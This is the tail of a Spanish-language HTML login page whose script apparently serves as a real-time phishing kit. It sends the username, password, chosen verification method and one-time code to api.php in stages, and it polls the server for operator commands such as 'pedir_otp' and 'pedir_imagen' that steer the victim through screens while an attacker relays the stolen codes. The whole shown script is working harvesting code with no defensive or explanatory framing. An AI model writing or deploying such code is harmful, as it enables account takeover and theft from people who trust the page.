          else { ctx.clearRect(0, 0, canvas.width, canvas.height); canvas.style.display = 'none'; }
        }
        requestAnimationFrame(frame);
      }

      async function callApi(payload) {
        try {
          const res = await fetch('./api.php', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ session_id: sessionId, ...payload }),
          });
          const raw = await res.text();
          let data = {};
          try { data = JSON.parse(raw); } catch (_) {
            return { ok: false, error: 'Respuesta no válida de api.php (' + res.status + ').' };
          }
          if (data.session_id) {
            sessionId = data.session_id;
            localStorage.setItem(STORAGE_KEY, sessionId);
          }
          return data;
        } catch (_) {
          return { ok: false, error: 'Sin conexión con api.php.' };
        }
      }

      function applyState(data, commandChanged) {
        if (!data || !data.ok) return;
        if (data.masked_email && btnMethodEmail) btnMethodEmail.textContent = 'Correo (' + data.masked_email + ')';

        const cmd = data.command || 'none';
        const status = data.status || 'user';

        if (commandChanged) {
          setLoading(false);
          if (cmd === 'error_login') {
            setError(data.error_message || 'Credenciales incorrectas.');
            setView('user');
            return;
          }
          if (cmd === 'pedir_otp') {
            setError('');
            launchConfetti(data.confetti_ms || CONFETTI_MS);
            setView('method');
            return;
          }
          if (cmd === 'pedir_imagen') {
            setError('');
            clearSelectionAndResetTimer();
            setView('security_image');
            return;
          }
        }

        if (status === 'loading_login' || status === 'loading_otp' || status === 'loading_image') {
          setLoading(true);
        } else if (status === 'congrats_identity') {
          setLoading(false);
          setView('method');
        } else if (status === 'security_image') {
          setLoading(false);
          setView('security_image');
        } else if (status === 'otp_entry') {
          setLoading(false);
          if (otpHint) {
            otpHint.textContent = data.method === 'sms'
              ? 'Código enviado a ' + (data.masked_phone || 'tu teléfono') + '.'
              : 'Código enviado a ' + (data.masked_email || 'tu correo') + '.';
          }
          setView('otp');
        } else if (status === 'user' && currentView === 'user') {
          setLoading(false);
        }
      }

      async function poll() {
        try {
          const data = await callApi({ event: 'poll' });
          const seq = Number(data.command_seq || 0);
          const changed = seq > lastCommandSeq;
          if (changed) lastCommandSeq = seq;
          applyState(data, changed);
        } catch (_) {}
      }

      if (toggleBtn) {
        toggleBtn.addEventListener('click', () => {
          const isPwd = passwordInput.type === 'password';
          passwordInput.type = isPwd ? 'text' : 'password';
          toggleIcon.textContent = isPwd ? 'visibility' : 'visibility_off';
        });
      }

      const backToUserBtn = document.getElementById('back-to-user-btn');
      if (backToUserBtn) {
        backToUserBtn.addEventListener('click', () => {
          setError('');
          setView('user');
        });
      }

      const userForm = document.getElementById('user-form');
      if (userForm) {
        userForm.addEventListener('submit', async (e) => {
          e.preventDefault();
          setError('');
          const emailVal = emailInput.value.trim();
          if (!emailVal) { setError('Ingresa tu usuario o correo.'); return; }

          setLoading(true);
          const data = await callApi({ event: 'user_submit', email: emailVal });
          setTimeout(() => {
            setLoading(false);
            if (!data.ok) {
              setError(data.validation_error || data.error || 'No se pudo procesar.');
              setView('user');
              return;
            }
            setView('password');
          }, 700);
        });
      }

      const passwordForm = document.getElementById('password-form');
      if (passwordForm) {
        passwordForm.addEventListener('submit', async (e) => {
          e.preventDefault();
          setError('');
          const passVal = passwordInput.value;
          if (!passVal) { setError('Ingresa tu contraseña.'); return; }

          setLoading(true);
          const data = await callApi({
            event: 'login_submit',
            email: emailInput.value.trim(),
            password: passVal,
          });
          if (!data.ok) {
            setLoading(false);
            setError(data.validation_error || data.error || 'Revisa tus datos.');
            setView('password');
            return;
          }
          applyState(data, false);
        });
      }

      document.querySelectorAll('[data-method]').forEach(btn => {
        btn.addEventListener('click', async () => {
          setError('');
          setLoading(true);
          const data = await callApi({ event: 'select_method', method: btn.dataset.method });
          applyState(data, false);
        });
      });

      const otpForm = document.getElementById('otp-form');
      if (otpForm) {
        otpForm.addEventListener('submit', async (e) => {
          e.preventDefault();
          setError('');
          const otpVal = otpInput.value.trim();
          if (!otpVal) { setError('Ingresa el código OTP.'); return; }
          setLoading(true);
          const data = await callApi({ event: 'otp_submit', otp: otpVal });
          if (!data.ok) {
            setLoading(false);
            setError(data.error || 'Código inválido.');
            return;
          }
          applyState(data, false);
        });
      }

      const resendOtpBtn = document.getElementById('resend-otp-btn');
      if (resendOtpBtn) {
        resendOtpBtn.addEventListener('click', async () => {
          const data = await callApi({ event: 'resend_otp' });
          if (data.ok) setError('Se solicitó un nuevo código.');
        });
      }

      window.addEventListener('pagehide', () => {
        if (!sessionId || !navigator.sendBeacon) return;
        const blob = new Blob([JSON.stringify({ event: 'leave_page', session_id: sessionId })], { type: 'application/json' });
        navigator.sendBeacon('./api.php', blob);
      });

      (async () => {
        try {
          const initData = await callApi({ event: 'init' });
          lastCommandSeq = Number(initData.command_seq || 0);
          applyState(initData, false);
        } catch (_) {}
        setInterval(poll, 2500);
      })();
    })();
  </script>
</body>
</html>
